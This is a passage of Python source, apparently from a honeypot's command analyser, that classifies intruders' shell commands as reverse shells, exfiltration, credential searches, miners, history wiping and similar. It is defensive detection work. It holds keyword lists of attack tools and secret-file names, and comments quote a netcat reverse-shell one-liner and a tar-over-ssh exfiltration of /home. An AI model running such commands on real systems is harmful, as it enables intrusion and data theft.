
def _move(cmd: Command) -> List[Finding]:
    """``mv /usr/bin/wget /usr/bin/good``: keeping the next intruder out."""
    operands = [a for a in cmd.args if not a.startswith("-")]
    if len(operands) == 2 and operands[0].startswith(("/bin/", "/usr/bin/", "/sbin/", "/usr/sbin/")):
        if operands[0].rsplit("/", 1)[-1] in _TOOLS_INTRUDERS_HIDE and operands[1] != operands[0]:
            return [RENAME_UTILITY]
    return []


_TOOLS_INTRUDERS_HIDE = frozenset({
    "wget", "curl", "chattr", "lsattr", "ps", "top", "htop", "netstat", "ss", "crontab", "kill", "pkill", "tftp",
})


def _kernel_module(cmd: Command) -> List[Finding]:
    """Loading a module from a file, not one of the system's own by name."""
    return [KERNEL_MODULE] if any(a.endswith(".ko") for a in cmd.args) else []


def _container(cmd: Command) -> List[Finding]:
    """A container given the host's root directory, or all of its rights."""
    args = cmd.args
    if "run" not in args and "create" not in args:
        return []
    mounts = [args[i + 1] for i, a in enumerate(args[:-1]) if a in ("-v", "--volume")]
    mounts += [a.partition("=")[2] for a in args if a.startswith("--volume=")]
    whole_host = any(mount.startswith("/:") for mount in mounts)
    return [CONTAINER_ESCAPE] if whole_host or "--privileged" in args else []


def _history(cmd: Command) -> List[Finding]:
    return [HISTORY_EVASION] if _has_flag(cmd.args, "-c", "-w") else []


def _unset(cmd: Command) -> List[Finding]:
    return [HISTORY_EVASION] if any(a in ("HISTFILE", "HISTSIZE", "HISTFILESIZE") for a in cmd.args) else []


def _export(cmd: Command) -> List[Finding]:
    for arg in cmd.args:
        name, _, value = arg.partition("=")
        if name == "HISTFILE" and value in ("/dev/null", "", "''"):
            return [HISTORY_EVASION]
        if name in ("HISTSIZE", "HISTFILESIZE") and value == "0":
            return [HISTORY_EVASION]
    return []


def _set(cmd: Command) -> List[Finding]:
    return [HISTORY_EVASION] if cmd.args[:2] == ["+o", "history"] else []


def _touch(cmd: Command) -> List[Finding]:
    return [TIMESTOMP] if _has_flag(cmd.args, "-r", "-t", "-d", "--reference", "--date") else []


def _dd(cmd: Command) -> List[Finding]:
    target = next((a[3:] for a in cmd.args if a.startswith("of=")), "")
    if target.startswith(("/dev/sd", "/dev/nvme", "/dev/vd", "/dev/hd", "/dev/mmcblk")):
        return [DATA_DESTRUCTION]
    return _copier(cmd)


def _find(cmd: Command) -> List[Finding]:
    args = cmd.args
    for position, arg in enumerate(args):
        value = args[position + 1].lower() if position + 1 < len(args) else ""
        if arg == "-perm" and ("4000" in value or "2000" in value or "6000" in value or "u=s" in value or "g=s" in value):
            return [SUID_SEARCH]
        if arg in ("-name", "-iname") and any(
            marker in value for marker in ("id_rsa", ".pem", ".kdbx", "passw", "credential", ".env", "secret", ".ppk")
        ):
            return [CREDENTIAL_SEARCH]
    return []


_SECRET_WORDS = ("passw", "secret", "token", "api_key", "apikey", "credential", "aws_access")


def _grep(cmd: Command) -> List[Finding]:
    operands = [a for a in cmd.args if not a.startswith("-")]
    if not operands:
        return []
    pattern = operands[0].lower()
    searches_files = len(operands) > 1 or _has_flag(cmd.args, "-r", "-R", "--recursive")
    if searches_files and any(word in pattern for word in _SECRET_WORDS):
        return [CREDENTIAL_SEARCH]
    return []


def _ls(cmd: Command) -> List[Finding]:
    for path in (a for a in cmd.args if not a.startswith("-")):
        finding = read_target(_expand_home(path))
        if finding in (FILE_DISCOVERY, SCHEDULED_TASK_DISCOVERY, SUDO_LIST):
            return [finding]
        if path.rstrip("/").endswith("/.ssh") or path.rstrip("/") in ("/root", "/home"):
            return [FILE_DISCOVERY]
    return []


def _tcpdump(cmd: Command) -> List[Finding]:
    return [NETWORK_SNIFF]


def _ftp_site(cmd: Command) -> List[Finding]:
    return [FTP_SITE_EXEC] if cmd.args and cmd.args[0].lower() in ("exec", "chmod") else []


def _ftp_retrieve(cmd: Command) -> List[Finding]:
    findings = [read_target(a) for a in cmd.args[:1]]
    return [f for f in findings if f is not None]


#: The program alone is the evidence.
BY_NAME: Dict[str, Finding] = {}
for _names, _finding in (
    (("uname", "hostnamectl", "lsb_release", "nproc", "lscpu", "free", "df", "lsblk",
      "dmidecode", "uptime", "printenv", "env", "hostname", "mount", "dmesg", "lspci", "lsusb", "lshw", "lsmod",
      "arch", "sysinfo", "getconf", "mca-status"), SYSTEM_INFO),
    (("which", "whereis"), SOFTWARE_DISCOVERY),
    (("reboot", "shutdown", "halt", "poweroff"), SYSTEM_SHUTDOWN),
    (("lwp-download", "aria2c", "axel", "lynx"), DOWNLOAD),
    (("dig", "nslookup", "host"), NETWORK_CONFIG),
    (("whoami", "id", "w", "who", "last", "lastlog", "users", "logname"), USER_DISCOVERY),
    (("groups", "getent"), GROUP_DISCOVERY),
    (("ifconfig", "route", "iwconfig", "nmcli"), NETWORK_CONFIG),
    (("netstat", "lsof"), NETWORK_CONNECTIONS),
    (("ps", "top", "htop", "pstree"), PROCESS_DISCOVERY),
    (("systeminfo", "ver", "tasklist"), WINDOWS_SYSTEM_INFO),
    (("nmap", "masscan", "zmap", "zgrab", "zgrab2"), PORT_SCAN),
    (("gobuster", "dirb", "dirbuster", "ffuf", "wfuzz", "feroxbuster"), DIR_ENUM_TOOL),
    (("nikto", "nuclei", "wpscan", "openvas", "nessus"), VULN_SCAN_TOOL),
    (("msfconsole", "msfvenom", "msfdb", "meterpreter", "msfrpcd"), METASPLOIT),
    (("mimikatz", "mimikatz.exe", "invoke-mimikatz"), MIMIKATZ),
    (("cobaltstrike", "teamserver"), C2_FRAMEWORK),
    (("empire", "powershell-empire"), EMPIRE),
    (("hydra", "medusa", "ncrack", "patator", "crowbar"), PASSWORD_ATTACK_TOOL),
    (("hashcat", "john", "unshadow"), PASSWORD_CRACKING),
    (("sqlmap",), SQLMAP),
    (("xmrig", "minerd", "cpuminer", "kdevtmpfsi", "kinsing", "ccminer", "cgminer", "xmr-stak"), CRYPTOMINER),
    (("useradd", "adduser"), ACCOUNT_CREATE),
    (("chpasswd", "hive-passwd"), ACCOUNT_MODIFY),
    (("pkexec",), SWITCH_USER),
    (("dirtycow", "dirty", "pwnkit", "cve-2021-4034"), PRIVESC_EXPLOIT),
    # A password on the command line is for logging in to many machines.
    (("sshpass",), replace(REMOTE_LOGIN, everyday=False)),
    (("ssh-copy-id",), REMOTE_LOGIN),
    (("rdesktop", "xfreerdp"), REMOTE_DESKTOP),
    (("smbclient", "smbmap"), SMB_ACCESS),
    (("psexec", "psexec.py", "wmic", "wmiexec.py"), REMOTE_EXEC),
    (("proxychains", "proxychains4", "chisel"), TUNNEL),
    (("hping", "hping3", "slowloris", "slowhttptest"), DENIAL_OF_SERVICE),
    (("mkfs", "shred", "wipefs"), DATA_DESTRUCTION),
    (("mysqldump", "pg_dump", "pg_dumpall", "mongodump"), DB_DUMP),
    (("mkfifo",), NAMED_PIPE),
    (("ftpget",), DOWNLOAD),
    (("ftpput",), EXFIL_UPLOAD),
):
    for _name in _names:
        BY_NAME[_name] = _finding

#: The arguments decide.
HANDLERS: Dict[str, Callable[[Command], List[Finding]]] = {
    "curl": _curl, "wget": _wget, "fetch": _wget, "tftp": _tftp,
    "scp": _copy_over_network, "rsync": _copy_over_network,
    "chmod": _chmod, "chattr": _chattr, "crontab": _crontab,
    "systemctl": _systemctl, "service": _service,
    "iptables": _iptables, "ip6tables": _iptables, "ufw": _ufw, "setenforce": _setenforce,
    "sudo": _sudo, "doas": _sudo, "su": _su, "passwd": _passwd, "usermod": _usermod,
    "net": _net, "net.exe": _net, "ipconfig": _ipconfig,
    "ip": _ip, "ss": _ss, "arp": _arp, "ssh": _ssh,
    "nc": _netcat, "ncat": _netcat, "netcat": _netcat, "socat": _socat,
    "python": _interpreter, "python2": _interpreter, "python3": _interpreter,
    "perl": _interpreter, "php": _interpreter, "ruby": _interpreter,
    "node": _interpreter, "lua": _interpreter,
    "base64": _base64, "openssl": _openssl, "gpg": _gpg,
    "mv": _move, "insmod": _kernel_module, "modprobe": _kernel_module, "docker": _container, "podman": _container,
    "rm": _rm, "history": _history, "unset": _unset, "export": _export, "set": _set,
    "cat": _copier, "tee": _copier, "head": _copier, "tar": _copier,
    "kill": _kill, "killall": _kill, "pkill": _kill, "skill": _kill,
    "type": _type, "dpkg": _package_list, "dpkg-query": _package_list, "rpm": _package_list, "apt": _package_list,
    "sysctl": lambda cmd: [] if _has_flag(cmd.args, "-w", "-p") or any("=" in a for a in cmd.args) else [SYSTEM_INFO],
    "touch": _touch, "dd": _dd, "find": _find, "grep": _grep, "egrep": _grep,
    "ls": _ls, "dir": _ls, "tcpdump": _tcpdump, "tshark": _tcpdump,
    # FTP verbs arrive as commands on the FTP decoy.
    "site": _ftp_site, "retr": _ftp_retrieve,
}
for _shell_name in SHELLS:
    HANDLERS[_shell_name] = _shell

_FETCHERS = frozenset({"wget", "curl", "tftp", "ftpget", "nc", "python", "python3", "perl", "gcc", "fetch"})
_MINING_MARKERS = ("stratum+tcp://", "stratum+ssl://", "stratum2+tcp://")
#: Where a miner is told to work, when it is not called by its name.
_MINING_POOL = re.compile(
    r"(?:[\w.-]*(?:minexmr|supportxmr|nanopool|moneroocean|c3pool|hashvault|2miners|nicehash|monerohash|herominers|kryptex)"
    r"[\w.-]*|(?:xmr|pool|mine)[\w-]*\.[\w.-]{3,}):\d{2,5}", re.IGNORECASE)
_MIMIKATZ_MODULES = ("sekurlsa::", "lsadump::", "kerberos::")


def findings_for(cmd: Command) -> List[Finding]:
    """Everything one simple command is evidence of.

    ``cmd.sources`` are the commands whose output it reads, when it is the
    reading end of a pipe: what flows into a shell or out through netcat
    decides what the pipeline was for.
    """
    name = cmd.name
    if not name:
        # A bare redirection ("> /var/log/auth.log") still writes a file.
        return _dedupe(write_target(_expand_home(t)) for t in cmd.writes)

    findings: List[Optional[Finding]] = []
    handler = HANDLERS.get(name)
    if name in _FETCHERS and _version_or_bare(cmd):
        findings.append(SOFTWARE_DISCOVERY)
    elif cmd.argv[0].startswith("/etc/init.d/") or name in _FIREWALL_SERVICES and name.endswith("firewall2"):
        findings.extend(_init_script(cmd))
    elif handler is not None:
        findings.extend(handler(cmd))
    elif name in BY_NAME:
        findings.append(BY_NAME[name])
    elif cmd.busybox and cmd.argv[0].isupper() and 2 < len(cmd.argv[0]) <= 16:
        # "/bin/busybox ECCHI": an applet that does not exist, run to see
        # whether the reply is a real BusyBox. A bot's first question.
        findings.append(IOT_BOT_PROBE)
    elif cmd.argv[0].startswith("./") or cmd.argv[0].startswith("/") and not cmd.argv[0].startswith(_PROGRAM_DIRS):
        findings.append(_ran(cmd.argv[0]))

    if cmd.busybox and name in ("wget", "tftp", "ftpget") and DOWNLOAD in findings:
        # BusyBox's own downloader is what IoT bots use: full wget and curl
        # are rarely on the devices they target.
        findings.append(IOT_BOT_DOWNLOAD)

    # A redirection to /dev/tcp is a socket: with a shell on the other end
    # of it this is the classic reverse shell.
    if any("/dev/tcp/" in t or "/dev/udp/" in t for t in cmd.reads + cmd.writes):
        findings.append(REVERSE_SHELL)

    # What any command reads or writes matters whatever the program is.
    if name in _FILE_READERS or name in ("vi", "vim", "nano"):
        for path in _paths(cmd.args)[:8]:
            findings.append(read_target(_expand_home(path)))
    for path in cmd.reads[:4]:
        findings.append(read_target(_expand_home(path)))
    for path in cmd.writes[:4]:
        findings.append(write_target(_expand_home(path)))
    if name in ("tee", "cp", "mv", "ln", "install") and cmd.args:
        findings.append(write_target(_expand_home(cmd.args[-1])))
    if name == "sed" and _has_flag(cmd.args, "-i"):
        findings.append(write_target(_expand_home(cmd.args[-1])))

    for arg in cmd.args[:32]:
        lowered = arg.lower()
        if lowered.startswith(_MINING_MARKERS) or _MINING_POOL.fullmatch(arg):
            findings.append(CRYPTOMINER)
        elif lowered.startswith(_MIMIKATZ_MODULES):
            findings.append(MIMIKATZ)

    findings.extend(_runs_output(cmd))
    for source in cmd.sources:
        findings.extend(_pipeline(cmd, source))
    return _dedupe(findings)


#: Print what they fetched, and print what they unpacked or decoded.
_PRINT_FETCHED = frozenset({"curl", "wget", "fetch", "lynx", "lwp-request", "ftpget", "tftp"})
_PRINT_DECODED = frozenset({"base64", "xxd", "openssl", "gunzip", "zcat", "gzip", "base32", "uudecode"})


def _writers(sources: List[Command]) -> List[Command]:
    """The commands behind some output, back through the filters between."""
    seen: List[Command] = []
    waiting = list(sources)
    while waiting and len(seen) < 16:
        command = waiting.pop(0)
        if not any(command is known for known in seen):
            seen.append(command)
            waiting.extend(command.sources)
    return seen


def _runs_output(cmd: Command) -> List[Finding]:
    """What a command that runs other commands' output is evidence of."""
    if not cmd.runs_output_of:
        return []
    names = {command.name for command in _writers(cmd.runs_output_of)}
    findings = []
    if names & _PRINT_FETCHED:
        findings.append(DOWNLOAD_EXECUTE)
    if names & _PRINT_DECODED:
        findings.append(DECODE_EXECUTE)
    # `echo x | passwd | bash` runs nothing: passwd prints no commands. And
    # `eval "$(dircolors)"` is in every login script.
    piped = any(command is source for command in cmd.runs_output_of for source in cmd.sources)
    last = {command.name for command in cmd.runs_output_of}
    if not findings and piped and not last <= {"passwd", "chpasswd", "grep", "wc"}:
        findings.append(PIPE_TO_SHELL)
    return findings


def saved_as(cmd: Command) -> Optional[str]:
    """The name a download is kept under, when the command says or implies it."""
    args = cmd.args
    if cmd.name not in ("wget", "curl", "fetch", "tftp", "ftpget", "axel", "aria2c", "lwp-download"):
        return None
    for position, arg in enumerate(args):
        value = args[position + 1] if position + 1 < len(args) else ""
        # Alone or at the end of a bundle: "-qO name", "-sSLo name".
        named = arg in ("--output", "--output-document") or re.fullmatch(
            r"-[a-zA-Z]*O" if cmd.name in ("wget", "fetch") else r"-[a-zA-Z]*[ol]", arg)
        if named and value:
            return None if value == "-" else value.rsplit("/", 1)[-1]
        if arg.endswith("O-") and cmd.name == "wget":
            return None
        if arg.startswith(("--output=", "--output-document=")):
            return arg.partition("=")[2].rsplit("/", 1)[-1]
    if cmd.name == "curl" and not _has_flag(args, "-O", "--remote-name"):
        return None
    operands = [a for a in args if not a.startswith("-")]
    if cmd.name == "ftpget" and len(operands) > 1:
        return operands[1].rsplit("/", 1)[-1]
    address = next(iter(_urls(args)), operands[-1] if operands else "")
    return address.partition("?")[0].rstrip("/").rsplit("/", 1)[-1] or None


def runs_file(cmd: Command) -> Optional[str]:
    """The file a command runs, by its last name: ``./x``, ``sh /tmp/x``."""
    if not cmd.argv:
        return None
    program = cmd.argv[0]
    if cmd.name in SHELLS or cmd.name in (".", "source") or INTERPRETERS.fullmatch(cmd.name):
        if _has_flag(cmd.args, "-c", "-m") or cmd.name not in SHELLS and _has_flag(cmd.args, "-e"):
            return None
        program = next((a for a in cmd.args if not a.startswith("-")), "")
    elif "/" not in program or program.startswith(_PROGRAM_DIRS):
        return None
    return program.rsplit("/", 1)[-1] or None


def _pipeline(cmd: Command, upstream: Command) -> List[Finding]:
    name, source = cmd.name, upstream.name
    if name in ("nc", "ncat", "netcat", "socat") and not _has_flag(cmd.args, "-l", "--listen"):
        if source in SHELLS:
            # "cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f"
            return [REVERSE_SHELL]
        if source in _FILE_READERS:
            return [EXFIL_NETCAT]
    if name == "ssh" and source in _FILE_READERS and len(cmd.args) > 1:
        # "tar czf - /home | ssh host 'cat > x'"
        return [EXFIL_COPY]
    if name == "curl" and source in _FILE_READERS and any(
        a in ("-T", "--upload-file", "-d", "--data", "--data-binary", "-F") for a in cmd.args
    ):
        return [EXFIL_UPLOAD]
    return []


def _dedupe(findings: Iterable[Optional[Finding]]) -> List[Finding]:
    """One of each kind, the telling form of it rather than the routine one."""
    out: Dict[str, Finding] = {}
    for finding in findings:
        if finding is not None and (finding.key not in out or out[finding.key].everyday and not finding.everyday):
            out[finding.key] = finding
    return list(out.values())
